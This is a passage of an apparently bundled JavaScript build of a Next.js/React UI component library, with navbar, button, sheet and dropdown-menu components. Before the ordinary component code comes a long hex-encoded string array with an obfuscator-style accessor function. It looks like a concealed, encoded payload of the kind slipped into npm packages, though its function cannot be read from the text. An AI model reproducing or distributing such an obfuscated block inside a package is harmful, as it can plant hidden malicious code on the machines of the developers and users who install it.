7463340090d0b05135c0446150b330d3340333a3833424633220d0d05010033423333330948090d4133460c0d46331a332b500a332902330350572946095a050e1a461c570e33430e4606330b46460206491b0e09460b46331e332e335733105757240c1d1b364b33410d33530b401b3b5a0b04373b5e4600470b0b57460c5e33000646471d33015046575c411b421207494606091b58465d1e4d595711460b335733164b1b573306570b4a33333046420b3b1d4933463a5b4146011207330b0a0133485746491c330c463321331f3c0b330d470e460f2011333357330e04333304331c4943011c45464933460d5800575043331d584f5b580e2a5857481b400f46590e2458463346104d0b57561a07463348460b574046405746521a041f4b1540460b5f460b1a064633570d063357550d10460b333b0d095a0d46464640590b1855461b465c565759330909330b42335c330a341c4606030a4846572d045b0e49335c37564f331c48330f461b41405852400d150b28461b1c46334b09034733461c590b094802412d0725461b04373357330b275a4633331b46210b1d33480b0138461c2d3740570b2949490e1d0e481a33495e1a0b0b03335d5843332846330d09334b46014d4033444143330b5506574f484657493337335c33241b0c4b1143573b043807460e530d3b15010d29464657071c334923052e0c3352043f1a46480c1e49570b4d333315154b0646461e1b460715572e1a3333332d041d33370d3315335848572b500e5e0c040d0b331c0a332d460b3346540c49181a01134341570a573b33580f1c290d331833463346380146460c3357570907561c01051c0e1c0d331a2b4c57373305011b46460d1857491a4a0a370551330a044633071c534e1e0e0107460b4b572d1d5d46495200483346154a35071e33570c115709571c42414645071101465a460930013357334c461b45460b3b461a481137550e3c491c29370d0d46573a02261b561846511f100b0004040c334a030b333333450e1e0d400b131b464903100f413b15443b344a184d10462f331c1d3309464a182546334a1c41010c5b36413e453346330a500b3b33460f0d571c31572657010d2c295d0b33294649330c333306331a1f03041e0d3346071a180b403351331a255757333333390d40015c57480b33434c334e1c4b464933414a200046521b4333330c572957580406570d1a5e1b571833464735331f0d483b3357574648450c0c461c331a0d3303320b40464609330e4649330f330e400b3b112d3b57060d3333330d193300183333461b460c57332b465e11332d09443d364601330c4015090133571b3310330d2d010d0c4f0d1a33461c45331b4f2833310406333a52331a000d540d06041b40443309573f010d46414f5748411c0946331b3b330b574703570f0b000146005a1f571d460b3330465e01460b0b1c1a1b335d0f4918460d33042933332a11333357332d1c015907460d33014a46493b274d46031d460a330b49404f3357330d0e04092d0b330b1a0d01573346050a3301513313460b490757460757405749333a331b1a572a1a40071c335c12485707474633004940441e3333262e1a551c0733481c0d3b09495c1c09575c215e1a10532833410305130c464f073346465a57331c5d11535746330c480b33330b4633570b3347061c3348490d0b1f5f41461b3357211c5733584601334646335c0b0533534c3307330b33114601054d2d490c483312074600491d1209060b0c01331c33372d570e151c3333330d0d1a3346451546225a33492950460e06154d4606333d33013333460e500b48561839574a48405b10490d500a0e2733131b410a1b0d104633333b5757460c330327330d5701331e1533460d463b331d3349331e3b484f0333293341591c2c581106070f111a2d38330d48460e071b1b493346334002130d480b1b41132a335747483f48104b4c4f494633381a33410b4257574b3d1f29575c1a181b4657554705465300335d460c48203307330c4d02334057483b5e0b464a335c041c33331c581509181c400f4933035846335740334c46330b1b074d533a0b5a46330c571b2b57460d570d2d33003b413349070b334646483307450b0545051b463b1c0b0700460d5c4657330b1346331b581a4951180d33465b1c0b573b1b460b0c463333125d4a1b5533464833331a4621335733574a5b3346573b0b110d0457574a3333015b5c0c3307041b33061b18074927010d111a3659350f083322335946574300481c33134933451c04333724333301330b01573b3b343333580c330d5704334533101a1c4033033340570d0b33213310330b09334c1a1b0b573b0133044d1c330b1a361a5733094a58335045493305321c462a0d330152545c1c550f46330b1c1f1b4e30331c57181b0a574a1b295746461b48514937415c154805184833512e1b1106000b59070b334605541b4b3b0b0b44331d3b332e561a0c461c4c1a4e571b5633465b493340483833331b055933460b57424607331d463d401c490e2935534e011546460949331b453a19334d4c46575d0a4446331b570a1a011c5957334146140457570b551b33073d1c2a293a5d48330b2b46200c27494a1c491c1a46571e52330e09050e465a0a0153335a581e4651012d0d55330f0f0133550c57460f33330b515137330c5c5c09575248544a041d460a490b0b063357071f27010457034333573346584d33331c460b46464007464646094646462d413333333f051c102f335e4157330c3029251d4d460d050f180e463f030b0b045e331a463333334824480b39455f50573329460b460b060e33590a57063333400d464f33574d58574846330b461d40334b0d1b0946135713415746573306333f1d5b3357070d332a0b0b3c330d331b154a1b404309093304461c07330554214633541d2106571c05480a415b12034a33401f1f49333b1433463d154a3358334a3310460d213b46575740460d41074641094633573300460b45394e33573346082a151b464546333b46330b0e0c08135d0b334012333307333c333346334503330f46414e074d333009581d2933573b0d01531d275a464f3b1846180e58011a0f3307100e484645334f04574a0b5705402e43043332460c48205a33011c01401d1033081a5748461d094656062e5757461b07330b3357100b431c09131d461c330b25570f334a46571857331a0a101346335857045c331305334846090957495c070b0b09531a480a36554f421c571a33185546570d330b0b0d01072046571b1257574406493333465c0f3352410404334c330441333346570f0b3329183305330e1a0b4501460e40573357333306460133095718464f5f57221f541b504a334c0c0b4a465818030b3358403357400d0b1030331a0137462f332e483c0d2046044633465b1a1b4656441c4a371f4d1b5746581c1b2d013357401b26294041065e0b4137070e5349325946460d041b0b33422440555f574833330b335f571e334e331e0633482757460c200f0b483333382d3309010b33401b463a585a5703570b150d0d0f0b040b5718403318330b08033318570d3d3357361a381c334653575f5748574033213357461a575920403b331a1f4607330d0106010b1b3350100b5701330d57014a1633481b095738334e32462157411141333333270b035b1b463305021d403c570644320d183357482716515733200e335d4f46011b46330d075a331b094957095724484050553a572855330c0d01463b41040c1c33335749330d33421b46480b46021a515748334e460b5e1b572a19593340151134571b575455580e08574006464a20330d1c50414a1b3a0e33464133334c06061b090b0e1e3346570f331c49335e111b46570b2933335b184633180d0c094633330b06154818464526131d054d120e180d1c1c5a3b0b335746410b11450b3308011b061941400e1133490b051a070d331d461b444b140f35090b05493b460d57130d0b1a331b04461a335700093333124633331f57050110570d5c400f571c5f4646484822570b4607574633495e112346464e491c01330e015701372b09334649400046480a49464c46140a25573b3b0133015733571c4c57335f04400133574637460c5750010429433749335333012d5746571c33571b203b57093a465748572001330d5746333809093a480918573349562f4c46330e461c46080b48574b41002a0c0b3357063340234e333b4046180958095f1c5533483357460b440c575b401b1a3328180b464e1c4d051c57550d13411b5e0b3b4640331b3b3a1c0d3333491c4606060d06331d46294c33072c041d0d33013a04590b3333364a331c224846570c1c1c46222a4f1c4632331246464637274b010c0957183a46410f4d46462809045b491d04344933071b1b33493340352707330106330d1b4d56330d0c58421a331a4c4c33330c461f33135b33335c33360b0b0b0a58410d0c464e4619341c3b5707140e2b0c103b53530c1a0d292d06331846330e155d0d0031570b33465e0a1a1c57140e3b0d46331540284c57460c0c183318330d460d33330d57090b460e0410334a460d585a1b464633331c44334c440d330e3610330a060c0452332e1a4058445746403713464b4c14060d0103090d5052464650464649464657464a574c0c074633574046473341100b06463333181d0e384133461c3309474c0d0e0b4a5b33401c411a180b4607331c334a433313275743403341181e334646331c461c5e57280d38344433334633030d570433493325330d490e5746454641090b0a2b01290b570446330f3333464c521b570a0c0157491b1a3340461e3b430b335d330b1c0b405b491b5a331c0445340f5d3b330c0d1a1133580b0a15483307571c49481a294746094602435c2c13333333393333572c090d524d57334f334b0a0d49330646461c4c5446463340060e53461a060d0e0933331c5257520b41480d580b29491c1418570c460d46570209461b0b1b5857060e574a334609572e4a1b350e015349070a1c46575a33471f59461115050121573c0b0b335700334d0f572a1b0d49573338044633015b591c5c03153342334633492d3339570f0b4133183347334f333315010e0e1b4633573333330e0d44490b335433424157411d0e57331c464b331b5857050e0d1a3311333b15481b574b401a5e2a06224b4a5b410a4f1c41440c33034e1a2d33464633460b40064d133b46460b0654330b0b3733575733005e1546572c4621450d060c18273b06573c4609574b1d33331c5646095a560640061b4e1c55103d090d231b0c33570d1b3b073d234646484601011b1b580b201b22331d571a1c40444f334b331c571f115733521c1c57220a485d321f5b1a3b33574807573e4c333b33332e0c043b0d0c5733490d11041c33333d50460e091b100d1a334a04570d46130b46570b460d075755050b334607461c1333335f4a1f48340d330b120b470346490c5639333b460b5d504046073357460b1e461c333309460133574633571c330b062633333b370a0b33330e1c0a5748461a57433306574e2a461b0b400933393340330a490b035741570f063305330b1e4b282d020b0133493355291b461c571946461240464c3b181506403757450b0d481a1c461b093346232201203333113b3b4633593346062c57313301330b1d0e1c373741571c2e2a3557411b41574546331b4a46461b332857291b182057271c1c33574b46413333070d570b100f064d1c3333095b333b334607465733463729403333010e491a4547490c42094046574a575a46333b0c0d0f221b103331484b4f3746405b384c200b061c410b33555b1b33494633335751570b330b550b473f33104606333d0d014824400407571a01333b0b0101000b544615004907492d1d29551d09024c0433100946093346330426411a3749573f33584c0b4846040c05060601332c4633575a0033333b4633331c044c46330e3346030b40460b2e141c33330256094105264644001b5709334857045c57334d333309400e40402257480d46460733334c4633463340580b3b184033404007404948330c461a440c0a46485127490136142d400c3315370b33503b47334721201f4b00461b0e400b0733461c021b2d105701000b49331f3357593357334b0d464646383333462957594659330e57483327333b27572007460b584115572d1b2d575c57510c0633353348074657461a0658331b115746120d4657121b2e010b5e511b5c375805575f5546284d371b3b5e1c4610465f3840574039074f48513348460d46001a1e4f4a332d532e095733154633590d01330c43460b330c52314157463733334e48570b460b3333570506410d465747574b40291c4104490957202933013312460d5751335d1a33330d5f323333465b051a090657460d0605415753330155461d1c1f3753250b46334646395746521c53103b445d1c4d0d1046410b151a33370e0a330d040b4609573a0e5733510b1c070c46154639494a333349593346181b3b0b1c375c4c3a33300e3352331d1a570905511f4e49285549571f550b540d480d04013953335b46074658563333031a460b25351a3333330148333346420e0849575533450b46330b4633334807333b054140092c3304415c3315573b0b3346483333541c463b57401f3333414f2f49330e0b031b40460133450e4633055749330b490c2601400b33510d03574a5612073b0153263357400c113307571b46331c0f1c1a3307581a463357060b203301100a0d0c07333349473b5b4927481b330b41330b0a57330b46423346573302333340290a57290b335741061b1e09460146460d334b1b46331b05330b461c4033094603444640410b373346330e330b0d0b330b5c5f3448200b0b010c1035571446334e0d331f041a4d33460f185752331c330248474544331c574833461a1b15444e1d5a374e38571b0e1046010a1b2d465c461f123309010e33571533460d153349010a3701570b060c460a5c0d06002a101203331815485648391004460e4a465718071b495a1f414e3340360b0b1c1c331c2d071a333c48134657330b0a1d0f46334607034000570d0e3c0c0d153a0d330141055711571843433346594c57463b51335757335704575b055c043304332a33400b064655062d333357402d4b3333495757463346330d574609584c0b460e33511948484033391a1046333b464046401b335957331a0d2f461b57103e57180d051d1b451c460d0d01460e460b464f0c335d574b1a54531246461d5033491d153357371a0d0a0903491d1518130f061b244d29572a0e23570a071c4d330b335d0b572d012d0b572a4e1010334e573300234457073f1e440433331b2700571b33462033410b5b574e474533093307121c09573b335b4940385e330d3533531c461a2f0b4840573f06000d4647464633570b351e48461b4e330a0b33463303464933414b054c3359330a331c333a0b1b3346075710150e4840334c00042b1e463b333b0b57334f0b54570033050b0e460b4613570b335b0d09480b331b3246075e0957400a03441a1c331a3b46330e46331a404955494c40332d37513c4657095f570940331033461d0b56471c312a07571c150c0d1b534e0e064b1a4e3f5b4e460b5933451b0e3a4b0153464b1c0b080619334946572e493355094648330b3340331a1a1a331b33330b0b1c0d333509335306461a0609330b3333433b320b33060e0d4a330b4633573f330f0e3e335704062d33074a0707330b481c46333323481046490b5c460b33231c131818574b0e1f0d334618574e060d10400e1846012d0e481b46334e1d535c2c461b263315460b3b57555750461c494a5757460948041146401a441d4057330b40333333461b0406491c243b4f333346461b013c1f49484038480a5a0941055c333346332a064e4033290b330b33480b461a3307484c4d265d46321c3301575815463e571c18334857550b0b434840053b33024909483b2e1a3307333b1c0c1e0a46540e5727134657574c3425480b07053846104846331c5a0e07045d090f132d0700332c0a1b2d494619140b1b0a071c4f0d400b091810011504550646072a454933241a33044d37333353044659455a150b0e420a0b2b414123480d101c05330c0d3046290c331c1a1b0046402d071c4e33100133051157354e5d3301331c0d100e1801010b333346381c1d01570b1c02151a490b030a460130463357334a333602552453460b011a584833575646184c330d1b33093304463346460e3342340546131c32571c0b1a2a0f46571b01331a335858330101401a495746473333120b0b330c0f40570c40465f4a33464918464c4633331b5b094049335c28574918484d57050146465733051a46150158335757091d1c46070e0b550b494c0b204618403433593b46021a462a574e46460b575c333333463302333f33281b0e23474610331b46401b46193b2f1c0b030b4021361b4b404629330b484b4b5733465d465f4606043b56332b4649330b035833060b49330b3300142c4d0b33000b483a0d461006230b464049335744570e570d4c0b3809460b005341461a57185756040b57335449332f331d2300091b10330b33095b1b0b0b0c570505550b331c3f334d0b57100d461646334e1a1b163333322b4004574646333b37464631313348090e0c3333335b33330a18460b3301465e463348465b541c3b330c0f06462b5741461a335715015240114816370d44333b2557373318004637465a463333440d062b3700010c0533334648540d181557015c33460756062e040037180b4a00274357010d572b334f460c481646330e3357183b5358462b010f40573b2e334c584600061c33444618334933040b5705494d0a2e5146401a5710441d4633402d465707330a5744570b3b3333571a570746570d2c571546405e4100495c0e564d460b4658573b565d0f33053b10302f1c01020b0d1a4f460f0d5e465840484c0e57573157370733330d4c330b191201090f5c03071c0b333306573b051c461c4e4646330a060e13335f495e094e46060b18335d491b3356495157480e5b460d491b0e1b1a2626132f570b1b460d33464655570450331e37330b330d3346330057080c572d1006063e18060e57462d4b2546332a49401047062257570b3b33580549321c332b0145460e334b0d33515006335a5733573333404636335b0c3846495e1a330b0d0e1c3b1f464059050b480b1a33123342460f370b5748331a0d2d334641411d575b0f41490c330133334733010b0f4d49331a33483346015f01460f0f1c12460d334e0c3633014c5733150b0d091c004d0b574c33401a4f0d444958460d332818495e1923330b1b40091006331c01573348071b334133075c0507000b0733575c571315481a0c401557460c0d48334649335033540d1a29451c5733484c46464115551d06015e420a051d3b334f33464607042d1e335e4632480b1c38091a010a130c5f411d4e0c49460b463340465733330e334610330d4c58040d5733403033290a1c5c014a335744571b4f5e5845333345331d334633570a462b4640092055541b0b573a49150d400632015c3d4253241c330d310b01402309460b4559304605571b0d335746493f33330649473351330f3b335746484646301813331a1b4849460d3e571b594649330b46334646571b070c18331b0d4b4b465e0308095a0509330d0b3357460c4033570d45335733240723584146201c4833273c33403b4657420033461533570f360b1b151d5d460046264049494a573b045611095a363322185557073b461100440b4b1d13413310330646330d4357331a290b57463e4631571046563b0d333b0f3333461b333546332d013357060d4e47330b335755400e090f16494c1b461a0a0b570e2d57462333464650553357570c0b2e461b49585749293f520b010f1c59490b0e33330a330d335b0546493315150d5758571b335133473340334f330e2d2e581c01064f0901344b0b0b4558460f335f0b04334433414e0d3c1e4625012e46532909334b3333090610335b1b36330b330b333c42340c0c33090d23360f210a07184333071c571d1a3341570522533833334209331d334a2d0904103358061a3357374640454a57071b0333461c1b53403b42104033021d463338050b55374601330a3315464629404a442757244f1a3349281a570e254d102c33332f573e3a0c1933163b4e4b335705334e473a3305334154463740485d5e2a3e493b47013d471c4650330f46280751153346595e331b333300334e481348330d3d0753462a40334e4c5700570b4c5b573346570a414f0240335e330402460f37330d40330b1d0a5733480d460b1e330909061e33491c5707465f461b074646494652333346463e460b0c1d5709040b5b1848100c46561c571c575901333349464c4933181b0b465733335c16484640573346461c1d1c460c3346424333011b331c4e4644471d1a460d120a471b4805330b1d040d4d2c2d461b0d050105550b410455460e570f1d27460d581c572c0e0e0d57371c3323045055331305091b33461a0b1d5f4a5c33564b460b0b034655331b533e0d3359464a4633333a33321a462a094c0b401c010b3b290c335857571e1a423b3d481333330e46331c335948333333375749494b04330d4657440d330a3d0b33571d33460c49331b332a460b07091d33330633335946331f0d40331f292b110d33370b334857040d574601402a0e13545c394d5b5746572c4606370c374e0c583b1133052f1b4057571a1b470c3347150103010420035a1c1a570729014a4d093340332a11572a461c48404140000904400006401d0b1c57331e5249333319090b370a5e1c4157574b481033330d0d0c5a4914034b045709381f1b404652572930182a465746574049011c4756461a01004f1b030d58241c0b0e5751465c333311223356405133464f5707041a50104600030c150633374346410101335b284b4d070e572e330b0d1f335757483b181c464633330d5757401f051f2b1a52464e05052c3b41150a071a4040440654575749571c0e33010c0a46590d461a53140b330c0446213357400d1b0d4f46460b50465b1c4600460b330c1b48071b33463e0d1b080157470e04461c59581c23460b1c571b15450d0b4648411a470b52573346461c0a4653151c0b06000c470b463346594633573b0b1d1b41481c33460e46543b481a570e33453341333b1a481b560b4c070d0e57522633330e05074646181a003b330710064916465946332f4b4601460b183333481a0b051d3346330b330d2944571b461b0b5f28330d1a0705533b335711153f33340e3a460e3340070b46180b0946071c5746570c03461148334015414633330415334e4b45490b090b46274607250b3333463a1946412f46335b0e57521f4b4833140933461b4d0b090633061846333313330b0e58460b1f340b1151495e1a480d460c1d060c1f4e0b4d4627061b58515358331633311a0b1507213b04330b2f1858331a0e3307051c2f570d0c373351330741330b01460f571c0106060b37400c574607311a1c3b00570b041a330a57001c334608491a0b0b57334857464607570b013355460b550b0b2304481c1e2d574b1b580133483307130b463d4146404a5733011452070c1c460d1337065600335c0a330c4646330504570b1e37595746330e095848461e1b010b462933460d490d573b5709460b333341414933575757472e464d010b493346043346464911571a050c090b3337462c330449333352083313070d33462a064657573339334933151f460b11453333031519070b1a0b460a3343462a0346140e4126005c3346310d1c0146330157200d1c330d331e4633460b330b4946570d46481a021f5e030b0d4a1c480f28210a0a3346140e06460b10465704481a270433460b0b454a1c57001a1c1d1306460b5f15333350332e5733571e3333461b465c281d0b4b5c0c061541470457335716410e1b5e0b464c3304330b33331b0d484657184c460b33482d18094c294c0d211a5a3359231b461d0b160c3358411a1933593348184646244114573b3433460c464b070b4007431c400b1a45201546330c381c0b40050c33570d0d0d33460d0b0c33331833331b33274633060c460933421a500d1805474646071040335e1d0c044858461b0d4b4910505a1915400a0d3333014625460c5a230d0b015f5a33465348331a1c0d3333061c555947330e481533070b1c4b0d1b57404a4606485e1d0b370e1c1c5749460d1c331b0b4e1d060b1a250a3307334657095a570d3357460446423313401a4a463733150e450c3b151a1a04060b414608034b330957181a1c0b33481c0d48332f0b285c434646412a0b334b461b48290b0d0b07571d331b1b0f550b2a1d04311c3b33452a4641583b33570b011a5246331b02571e1a0b46460d33460b1a524e460b331a0f461448330146334218010b101c1c334b331b3b511b01461c393307010b191d1a4833200141270e10040057070b0c33461c46583320013340400157334746571c460e073e0a4d33102857050d2d0d250f331f330b334a46582a011b09094846331f30403301191f1b480b46465f080f4802070a482a043c3340074657403301481c334718490b2a280b0c441c491546090a011a4a1f403a57573333010d40333e100e093347295a42330c180f01063357460b5749490f3633040b01573333333347481e43570d33330b333311363b1c0e0b551a0c53464831333342333312331b46460d2f0b4b333341571f00570b485f1d40331c464a3341010559463c090d57460d1b1d57461a483b46460d0b140b570f33101c464d590157463333060d0b4e0c481a570b460b3b0920461b33293e4942524546331c0746460d07460b4e010b57331d5810374c38191a071f1045461b41010e57090b1a054833400b2a0d1c330c200748061c333357051533333a3300444c330d3b0d465214454855131c5633331d460748522f2d061333105715331b0d2d4926331a460a5c0b484653550b100b5633094a5a4a1c0e570b464a421f5733463304575a465c01010b4d37464601065757464b4646460c413b570b0a3333091146461b4046330146115733465e1c524c4c2d330c2f1b0b0c464a4f271a100b0a1540440b0b4840491a1c0b465f2c3b57200f41180905570b4633060d2001573b57410b46570342332f1a0d0b5037023555075d57573346231a0b1833051c570b295751330704060e1a3a0e485733013340185b33330b19573a55571b3353460e3346334c461f0b1a332046334c570b5746570e33090e0c0b0a333333480e04460b0b0a33334658011b0c04575033404740520506461d335733335e1a330d460b48460d33333b465220070d4037044c183333334b0a331a0c46071133462c10061f40330c0709460c1a0c050d4c0b05464606595c093b1e4646575300011c040757330b460f1d464804485718294e41330b1b2a4646573304483309574e3333291c45500b331344570e0a463b5f0d0b463d2e331859461c0201334146465746063347332a3302090c440c3333370b2e433357070c27334348330d03140a1b4833574a46402c33573333064c090401330b01540b1d0a5a33','5d5d5e505c5b263c2b1e0302','505c515d5c5b5a38012a3d0138','1b04010b0d','59595f595f5c5b053c0611251d','5d505c5e5a58222f2e3c0227','1c0b0e061c0904051b010707181f060d020a0f1a031d001c191a11101a1e071d1b0c0b0b12','1a051c020b0d074b0a4b','5a091b0c2e253f'];iOAUAlks=function(){return IFf$qzpt_vSeFanpnqSUzDsC;};return iOAUAlks();}
// src/components/navbar/navbar.tsx
var import_react = require("react");
var import_link = __toESM(require("next/link"));
var import_navigation = require("next/navigation");
var import_framer_motion = require("framer-motion");
var import_lucide_react4 = require("lucide-react");
// src/lib/utils.ts
var import_clsx = require("clsx");
var import_tailwind_merge = require("tailwind-merge");
function cn() {
    for(var _len = arguments.length, inputs = new Array(_len), _key = 0; _key < _len; _key++){
        inputs[_key] = arguments[_key];
    }
    return (0, import_tailwind_merge.twMerge)((0, import_clsx.clsx)(inputs));
}
function formatDateTime(date) {
    if (!date) return "N/A";
    var d = typeof date === "string" ? new Date(date) : date;
    return d.toLocaleString("en-US", {
        hour: "2-digit",
        minute: "2-digit",
        second: "2-digit",
        hour12: false,
        year: "numeric",
        month: "2-digit",
        day: "2-digit"
    });
}
// src/components/ui/button.tsx
var React = __toESM(require("react"));
var import_react_slot = require("@radix-ui/react-slot");
var import_class_variance_authority = require("class-variance-authority");
var import_jsx_runtime = require("react/jsx-runtime");
var buttonVariants = (0, import_class_variance_authority.cva)("inline-flex items-center justify-center gap-2 whitespace-nowrap rounded-md text-sm font-medium transition-colors focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring disabled:pointer-events-none disabled:opacity-50 [&_svg]:pointer-events-none [&_svg]:size-4 [&_svg]:shrink-0", {
    variants: {
        variant: {
            default: "bg-primary text-primary-foreground shadow hover:bg-primary/90",
            destructive: "bg-destructive text-destructive-foreground shadow-sm hover:bg-destructive/90",
            outline: "border border-input bg-background shadow-sm hover:bg-accent hover:text-accent-foreground",
            secondary: "bg-secondary text-secondary-foreground shadow-sm hover:bg-secondary/80",
            ghost: "hover:bg-accent hover:text-accent-foreground",
            link: "text-primary underline-offset-4 hover:underline"
        },
        size: {
            default: "h-9 px-4 py-2",
            sm: "h-8 rounded-md px-3 text-xs",
            lg: "h-10 rounded-md px-8",
            icon: "h-9 w-9"
        }
    },
    defaultVariants: {
        variant: "default",
        size: "default"
    }
});
var Button = React.forwardRef(function(_param, ref) {
    var className = _param.className, variant = _param.variant, size = _param.size, _param_asChild = _param.asChild, asChild = _param_asChild === void 0 ? false : _param_asChild, props = _object_without_properties(_param, [
        "className",
        "variant",
        "size",
        "asChild"
    ]);
    var Comp = asChild ? import_react_slot.Slot : "button";
    return /* @__PURE__ */ (0, import_jsx_runtime.jsx)(Comp, _object_spread({
        className: cn(buttonVariants({
            variant: variant,
            size: size,
            className: className
        })),
        ref: ref
    }, props));
});
Button.displayName = "Button";
// src/components/ui/sheet.tsx
var React2 = __toESM(require("react"));
var SheetPrimitive = __toESM(require("@radix-ui/react-dialog"));
var import_class_variance_authority2 = require("class-variance-authority");
var import_lucide_react = require("lucide-react");
var import_jsx_runtime2 = require("react/jsx-runtime");
var Sheet = SheetPrimitive.Root;
var SheetTrigger = SheetPrimitive.Trigger;
var SheetClose = SheetPrimitive.Close;
var SheetPortal = SheetPrimitive.Portal;
var SheetOverlay = React2.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime2.jsx)(SheetPrimitive.Overlay, _object_spread_props(_object_spread({
        className: cn("fixed inset-0 z-50 bg-black/80  data-[state=open]:animate-in data-[state=closed]:animate-out data-[state=closed]:fade-out-0 data-[state=open]:fade-in-0", className)
    }, props), {
        ref: ref
    }));
});
SheetOverlay.displayName = SheetPrimitive.Overlay.displayName;
var sheetVariants = (0, import_class_variance_authority2.cva)("fixed z-50 gap-4 bg-background p-6 shadow-lg transition ease-in-out data-[state=closed]:duration-300 data-[state=open]:duration-500 data-[state=open]:animate-in data-[state=closed]:animate-out", {
    variants: {
        side: {
            top: "inset-x-0 top-0 border-b data-[state=closed]:slide-out-to-top data-[state=open]:slide-in-from-top",
            bottom: "inset-x-0 bottom-0 border-t data-[state=closed]:slide-out-to-bottom data-[state=open]:slide-in-from-bottom",
            left: "inset-y-0 left-0 h-full w-3/4 border-r data-[state=closed]:slide-out-to-left data-[state=open]:slide-in-from-left sm:max-w-sm",
            right: "inset-y-0 right-0 h-full w-3/4 border-l data-[state=closed]:slide-out-to-right data-[state=open]:slide-in-from-right sm:max-w-sm"
        }
    },
    defaultVariants: {
        side: "right"
    }
});
var SheetContent = React2.forwardRef(function(_param, ref) {
    var _param_side = _param.side, side = _param_side === void 0 ? "right" : _param_side, className = _param.className, children = _param.children, props = _object_without_properties(_param, [
        "side",
        "className",
        "children"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime2.jsxs)(SheetPortal, {
        children: [
            /* @__PURE__ */ (0, import_jsx_runtime2.jsx)(SheetOverlay, {}),
            /* @__PURE__ */ (0, import_jsx_runtime2.jsxs)(SheetPrimitive.Content, _object_spread_props(_object_spread({
                ref: ref,
                className: cn(sheetVariants({
                    side: side
                }), className)
            }, props), {
                children: [
                    /* @__PURE__ */ (0, import_jsx_runtime2.jsxs)(SheetPrimitive.Close, {
                        className: "absolute right-4 top-4 rounded-sm opacity-70 ring-offset-background transition-opacity hover:opacity-100 focus:outline-none focus:ring-2 focus:ring-ring focus:ring-offset-2 disabled:pointer-events-none data-[state=open]:bg-secondary",
                        children: [
                            /* @__PURE__ */ (0, import_jsx_runtime2.jsx)(import_lucide_react.X, {
                                className: "h-4 w-4"
                            }),
                            /* @__PURE__ */ (0, import_jsx_runtime2.jsx)("span", {
                                className: "sr-only",
                                children: "Close"
                            })
                        ]
                    }),
                    children
                ]
            }))
        ]
    });
});
SheetContent.displayName = SheetPrimitive.Content.displayName;
var SheetHeader = function(_param) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime2.jsx)("div", _object_spread({
        className: cn("flex flex-col space-y-2 text-center sm:text-left", className)
    }, props));
};
SheetHeader.displayName = "SheetHeader";
var SheetFooter = function(_param) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime2.jsx)("div", _object_spread({
        className: cn("flex flex-col-reverse sm:flex-row sm:justify-end sm:space-x-2", className)
    }, props));
};
SheetFooter.displayName = "SheetFooter";
var SheetTitle = React2.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime2.jsx)(SheetPrimitive.Title, _object_spread({
        ref: ref,
        className: cn("text-lg font-semibold text-foreground", className)
    }, props));
});
SheetTitle.displayName = SheetPrimitive.Title.displayName;
var SheetDescription = React2.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime2.jsx)(SheetPrimitive.Description, _object_spread({
        ref: ref,
        className: cn("text-sm text-muted-foreground", className)
    }, props));
});
SheetDescription.displayName = SheetPrimitive.Description.displayName;
// src/components/navbar/theme-toggle.tsx
var React4 = __toESM(require("react"));
var import_lucide_react3 = require("lucide-react");
var import_next_themes = require("next-themes");
// src/components/ui/dropdown-menu.tsx
var React3 = __toESM(require("react"));
var DropdownMenuPrimitive = __toESM(require("@radix-ui/react-dropdown-menu"));
var import_lucide_react2 = require("lucide-react");
var import_jsx_runtime3 = require("react/jsx-runtime");
var DropdownMenu = DropdownMenuPrimitive.Root;
var DropdownMenuTrigger = DropdownMenuPrimitive.Trigger;
var DropdownMenuGroup = DropdownMenuPrimitive.Group;
var DropdownMenuPortal = DropdownMenuPrimitive.Portal;
var DropdownMenuSub = DropdownMenuPrimitive.Sub;
var DropdownMenuRadioGroup = DropdownMenuPrimitive.RadioGroup;
var DropdownMenuSubTrigger = React3.forwardRef(function(_param, ref) {
    var className = _param.className, inset = _param.inset, children = _param.children, props = _object_without_properties(_param, [
        "className",
        "inset",
        "children"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime3.jsxs)(DropdownMenuPrimitive.SubTrigger, _object_spread_props(_object_spread({
        ref: ref,
        className: cn("flex cursor-default gap-2 select-none items-center rounded-sm px-2 py-1.5 text-sm outline-none focus:bg-accent data-[state=open]:bg-accent [&_svg]:pointer-events-none [&_svg]:size-4 [&_svg]:shrink-0", inset && "pl-8", className)
    }, props), {
        children: [
            children,
            /* @__PURE__ */ (0, import_jsx_runtime3.jsx)(import_lucide_react2.ChevronRight, {
                className: "ml-auto"
            })
        ]
    }));
});
DropdownMenuSubTrigger.displayName = DropdownMenuPrimitive.SubTrigger.displayName;
var DropdownMenuSubContent = React3.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime3.jsx)(DropdownMenuPrimitive.SubContent, _object_spread({
        ref: ref,
        className: cn("z-50 min-w-[8rem] overflow-hidden rounded-md border bg-popover p-1 text-popover-foreground shadow-lg data-[state=open]:animate-in data-[state=closed]:animate-out data-[state=closed]:fade-out-0 data-[state=open]:fade-in-0 data-[state=closed]:zoom-out-95 data-[state=open]:zoom-in-95 data-[side=bottom]:slide-in-from-top-2 data-[side=left]:slide-in-from-right-2 data-[side=right]:slide-in-from-left-2 data-[side=top]:slide-in-from-bottom-2", className)
    }, props));
});
DropdownMenuSubContent.displayName = DropdownMenuPrimitive.SubContent.displayName;
var DropdownMenuContent = React3.forwardRef(function(_param, ref) {
    var className = _param.className, _param_sideOffset = _param.sideOffset, sideOffset = _param_sideOffset === void 0 ? 4 : _param_sideOffset, props = _object_without_properties(_param, [
        "className",
        "sideOffset"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime3.jsx)(DropdownMenuPrimitive.Portal, {
        children: /* @__PURE__ */ (0, import_jsx_runtime3.jsx)(DropdownMenuPrimitive.Content, _object_spread({
            ref: ref,
            sideOffset: sideOffset,
